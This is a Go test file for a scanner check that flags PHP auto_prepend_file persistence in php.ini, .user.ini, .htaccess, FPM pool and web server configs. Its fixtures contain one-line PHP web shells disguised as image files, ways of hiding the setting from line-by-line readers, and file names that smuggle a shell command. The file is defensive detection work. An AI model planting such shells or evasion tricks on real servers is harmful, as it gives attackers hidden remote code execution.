package webshell

import (
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
)

// The relevant part of the php.ini that Debian, Ubuntu and the Red Hat
// family ship: both settings present and empty.
const defaultPHPIni = `[PHP]
; Automatically add files before PHP document.
; https://php.net/auto-prepend-file
auto_prepend_file =

; Automatically add files after PHP document.
; https://php.net/auto-append-file
auto_append_file =
allow_url_fopen = On
; Whether to allow include/require to open URLs (like https:// or ftp://) as files.
allow_url_include = Off
;auto_prepend_file = /tmp/commented.php
`

const defaultPool = `[www]
user = www-data
listen = /run/php/php8.2-fpm.sock
pm = dynamic
;php_admin_value[sendmail_path] = /usr/sbin/sendmail -t -i -f www@my.domain.com
;php_flag[display_errors] = off
;php_admin_value[auto_prepend_file] = /tmp/commented.php
php_admin_value[error_log] = /var/log/fpm-php.www.log
`

func TestPrependDefaultsAreQuiet(t *testing.T) {
	fs := checktest.NewFS(t)
	// Edited by the administrator (memory_limit), so not skipped as
	// "unchanged": the defaults themselves must give nothing.
	fs.File("/etc/php/8.2/fpm/php.ini", defaultPHPIni+"memory_limit = 512M\n", 0o644)
	fs.File("/etc/php/8.2/cli/php.ini", defaultPHPIni, 0o644)
	fs.File("/etc/php/8.2/fpm/conf.d/10-opcache.ini", "zend_extension=opcache.so\n", 0o644)
	fs.File("/etc/php/8.2/fpm/pool.d/www.conf", defaultPool, 0o644)
	fs.File("/etc/php.ini", defaultPHPIni, 0o644)
	fs.File("/etc/php-fpm.d/www.conf", defaultPool, 0o644)
	fs.File("/etc/nginx/sites-enabled/default", "server {\n  root /var/www/html;\n  location ~ \\.php$ {\n    fastcgi_param SCRIPT_FILENAME $document_root$fastcgi_script_name;\n    # fastcgi_param PHP_VALUE \"auto_prepend_file=/tmp/x.php\";\n  }\n}\n", 0o644)
	// aaPanel writes this into every site: no prepend file in it.
	fs.File("/var/www/html/.user.ini", "open_basedir=/var/www/html/:/tmp/\n", 0o644)
	fs.File("/var/www/html/.htaccess", "# BEGIN WordPress\nRewriteEngine On\nphp_value upload_max_filesize 64M\nphp_value auto_prepend_file none\n# END WordPress\n", 0o644)
	fs.File("/var/www/html/index.php", "<?php echo 'hi';\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	if len(got) != 0 {
		t.Errorf("want nothing, got:\n%s", checktest.Dump(got))
	}
}

func TestPrependSuspicious(t *testing.T) {
	shell := `<?php @eval($_POST["k"]); ?>`
	cases := []struct {
		name, file, content, marker, why string
		extra                            map[string]string
	}{
		{"user.ini picture in uploads", "/var/www/html/.user.ini", "auto_prepend_file=/var/www/html/wp-content/uploads/2026/logo.jpg\n", "logo.jpg", "upload",
			map[string]string{"/var/www/html/wp-content/uploads/2026/logo.jpg": shell}},
		{"user.ini relative picture", "/var/www/html/shop/.user.ini", "auto_append_file = \"favicon.ico\"\n", "favicon.ico", "named like a picture",
			map[string]string{"/var/www/html/shop/favicon.ico": "GIF89a<?php system($_GET['c']);"}},
		{"htaccess tmp", "/var/www/html/.htaccess", "php_value auto_prepend_file /tmp/sess_a1\n", "/tmp/sess_a1", "temporary", nil},
		{"php.ini hidden", "/etc/php/8.2/fpm/php.ini", defaultPHPIni + "auto_prepend_file = '/var/www/.cache/init.php'\n", "/var/www/.cache/init.php", "hidden", nil},
		{"conf.d web shell content", "/etc/php/8.2/fpm/conf.d/99-perf.ini", "auto_prepend_file=/usr/share/php/perf.php\n", "/usr/share/php/perf.php", "runs PHP code sent in a web request",
			map[string]string{"/usr/share/php/perf.php": shell}},
		{"fpm pool", "/etc/php-fpm.d/www.conf", defaultPool + "php_admin_value[auto_prepend_file] = /dev/shm/.p\n", "/dev/shm/.p", "temporary", nil},
		{"nginx PHP_VALUE", "/etc/nginx/conf.d/site.conf", "server {\n  root /var/www/html;\n  location ~ \\.php$ {\n    fastcgi_param PHP_VALUE \"auto_prepend_file=/var/tmp/a.php \\n allow_url_include=On\";\n  }\n}\n", "/var/tmp/a.php", "temporary", nil},
		{"apache vhost", "/etc/apache2/sites-enabled/000-default.conf", "<VirtualHost *:80>\n  DocumentRoot /var/www/html\n  php_admin_value auto_prepend_file \"/var/www/html/images/1.png\"\n</VirtualHost>\n", "1.png", "named like a picture", nil},
		{"stream", "/var/www/html/.user.ini", "auto_prepend_file = php://input\n", "php://input", "not a file on this server", nil},
		{"panel layout", "/www/server/php/82/etc/php.ini", "auto_prepend_file = /www/wwwroot/site/upload/x.txt\n", "x.txt", "upload", nil},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			fs := checktest.NewFS(t)
			fs.File("/var/www/html/index.php", "<?php echo 'hi';\n", 0o644)
			fs.File(c.file, c.content, 0o644)
			for p, content := range c.extra {
				fs.File(p, content, 0o644)
			}
			got := checktest.Run(t, Check{}, fs.Context())
			var f check.Finding
			for _, g := range checktest.Find(got, c.marker) {
				if strings.HasPrefix(g.Key, "php:") {
					f = g
				}
			}
			if f.Severity != check.Suspicious || f.Path != c.file {
				t.Fatalf("want a Suspicious finding about %s in %s, got:\n%s", c.marker, c.file, checktest.Dump(got))
			}
			if !strings.Contains(f.Reason, c.why) {
				t.Errorf("reason does not say %q: %s", c.why, f.Reason)
			}
			if f.Verify == "" || f.Benign == "" || f.Fingerprint == "" {
				t.Errorf("finding does not explain itself: %+v", f)
			}
		})
	}
}

// A security plugin's firewall file is a Review that names the file and
// says what usually causes it; the name alone never lowers the grade.
func TestPrependReview(t *testing.T) {
	fs := checktest.NewFS(t)
	waf := "<?php\n// Before removing this file, please verify the PHP ini setting `auto_prepend_file` does not point to this.\nif (file_exists(__DIR__.'/wp-content/plugins/wordfence/waf/bootstrap.php')) {\n\tdefine(\"WFWAF_LOG_PATH\", __DIR__.'/wp-content/wflogs/');\n\tinclude_once __DIR__.'/wp-content/plugins/wordfence/waf/bootstrap.php';\n}\n"
	fs.File("/var/www/html/wordfence-waf.php", waf, 0o644)
	fs.File("/var/www/html/.user.ini", "; Wordfence WAF\nauto_prepend_file = '/var/www/html/wordfence-waf.php'\n; END Wordfence WAF\n", 0o644)
	fs.File("/var/www/html/index.php", "<?php echo 'hi';\n", 0o644)
	// The same name with a web shell inside is not excused.
	fs.File("/var/www/shop/wordfence-waf.php", `<?php @eval($_POST["k"]);`, 0o644)
	fs.File("/var/www/shop/.htaccess", "php_value auto_prepend_file '/var/www/shop/wordfence-waf.php'\n", 0o644)
	fs.File("/etc/php/8.2/fpm/php.ini", defaultPHPIni+"allow_url_include = On\n", 0o644)
	fs.File("/etc/php/8.2/fpm/conf.d/99-profiler.ini", "auto_prepend_file = xhprof/header.php\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Review, "php:/var/www/html/.user.ini")
	if f.Severity != check.Review || !strings.Contains(f.Title, "/var/www/html/wordfence-waf.php") || !strings.Contains(f.Benign, "Wordfence") {
		t.Errorf("WAF plugin finding: %s %s / %s", f.Severity, f.Title, f.Benign)
	}
	if f.Evidence["file_sha256"] == "" {
		t.Errorf("no hash of the prepend file in the evidence: %v", f.Evidence)
	}
	checktest.Want(t, got, check.Suspicious, "php:/var/www/shop/.htaccess")
	f = checktest.Want(t, got, check.Review, "allow_url_include")
	if f.Severity != check.Review {
		t.Errorf("allow_url_include: %s", f.Severity)
	}
	f = checktest.Want(t, got, check.Review, "xhprof/header.php")
	if f.Severity != check.Review || !strings.Contains(f.Evidence["note"], "include_path") {
		t.Errorf("relative prepend file: %+v", f)
	}
	// Changing the prepend file's content changes the fingerprint, so an
	// accepted finding comes back.
	before := checktest.Want(t, got, check.Review, "php:/var/www/html/.user.ini").Fingerprint
	fs.File("/var/www/html/wordfence-waf.php", waf+"// changed\n", 0o644)
	after := checktest.Want(t, checktest.Run(t, Check{}, fs.Context()), check.Review, "php:/var/www/html/.user.ini").Fingerprint
	if before == after {
		t.Error("fingerprint did not change with the prepend file")
	}
}

func TestPrependPackagedIniSkipped(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/php/8.2/fpm/conf.d/20-agent.ini", "auto_prepend_file = /usr/share/agent/prepend.php\n", 0o644)
	fs.Owned("/etc/php/8.2/fpm/conf.d/20-agent.ini", "vendor-agent", "")
	if got := checktest.Run(t, Check{}, fs.Context()); len(got) != 0 {
		t.Errorf("unchanged packaged settings file reported:\n%s", checktest.Dump(got))
	}
	// A name that would run a command if pasted unquoted.
	fs2 := checktest.NewFS(t)
	fs2.File("/var/www/html/.user.ini", "auto_prepend_file = /var/www/html/a;id.php\n", 0o644)
	fs2.File("/etc/php/8.2/fpm/conf.d/x.ini", "auto_prepend_file = \"/var/www/html/a b;id.php\"\n", 0o644)
	got := checktest.Run(t, Check{}, fs2.Context())
	if checktest.VerifyQuoted(t, got, "/var/www/html/a b;id.php") == 0 {
		t.Errorf("no Verify command mentions the odd name:\n%s", checktest.Dump(got))
	}
}

// Ways of writing the setting so that a line-by-line reader misses it.
func TestPrependEvasion(t *testing.T) {
	shell := `<?php @eval($_POST["k"]); ?>`
	const pic = "/var/www/html/uploads/x.jpg"
	cases := []struct {
		name, file, content string
		extra               map[string]string
	}{
		{"htaccess line continuation", "/var/www/html/.htaccess", "php_value \\\n  auto_prepend_file \\\n  uploads/x.jpg\n", nil},
		{"htaccess continuation CRLF", "/var/www/html/.htaccess", "php_value auto_prepend_file \\\r\n " + pic + "\r\n", nil},
		{"byte order mark", "/var/www/html/.user.ini", "\xef\xbb\xbfauto_prepend_file\t=\t" + pic + "\r\n", nil},
		{"windows line ends", "/var/www/html/.user.ini", "; settings\r\nauto_prepend_file = " + pic + "\r\n", nil},
		{"windows line ends htaccess", "/var/www/html/.htaccess", "RewriteEngine On\r\nphp_value auto_prepend_file " + pic + "\r\n", nil},
		{"padded with comments", "/var/www/html/.user.ini", strings.Repeat(";", 3<<20) + "\nauto_prepend_file = " + pic + "\n", nil},
		{"padded htaccess", "/var/www/html/.htaccess", strings.Repeat("# padding\n", 300000) + "php_value auto_prepend_file " + pic + "\n", nil},
		{"renamed user.ini", "/var/www/html/.config.ini", "auto_prepend_file = " + pic + "\n",
			map[string]string{"/etc/php/8.2/fpm/php.ini": defaultPHPIni + "user_ini.filename = \".config.ini\"\n"}},
		{"renamed user.ini by pool", "/var/www/html/site.cfg", "auto_prepend_file = uploads/x.jpg\n",
			map[string]string{"/etc/php/8.2/fpm/pool.d/www.conf": defaultPool + "php_admin_value[user_ini.filename] = site.cfg\n"}},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			fs := checktest.NewFS(t)
			fs.File("/var/www/html/index.php", "<?php echo 'hi';\n", 0o644)
			fs.File(pic, shell, 0o644)
			fs.File(c.file, c.content, 0o644)
			for p, content := range c.extra {
				fs.File(p, content, 0o644)
			}
			got := checktest.Run(t, Check{}, fs.Context())
			for _, g := range got {
				if g.Path == c.file && g.Severity == check.Suspicious && strings.HasPrefix(g.Key, "php:") && strings.Contains(g.Title, pic) {
					return
				}
			}
			t.Fatalf("want a Suspicious finding about %s in %s, got:\n%s", pic, c.file, checktest.Dump(got))
		})
	}
}

// A per-directory settings file too large to read is reported, not skipped.
func TestPrependSettingsFileTooLarge(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/var/www/html/index.php", "<?php echo 'hi';\n", 0o644)
	fs.File("/var/www/html/.user.ini", strings.Repeat(";", int(maxSettings)+10)+"\nauto_prepend_file = /var/www/html/a.php\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Review, "/var/www/html/.user.ini")
	if !strings.Contains(f.Title, "too large") {
		t.Errorf("title: %s", f.Title)
	}
}

// A file named like a renamed settings file is not read as one unless PHP
// is told to.
func TestOtherIniNamesAreNotSettings(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/var/www/html/index.php", "<?php echo 'hi';\n", 0o644)
	fs.File("/var/www/html/.config.ini", "auto_prepend_file = /var/www/html/uploads/x.jpg\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	if len(got) != 0 {
		t.Errorf("want nothing, got:\n%s", checktest.Dump(got))
	}
}
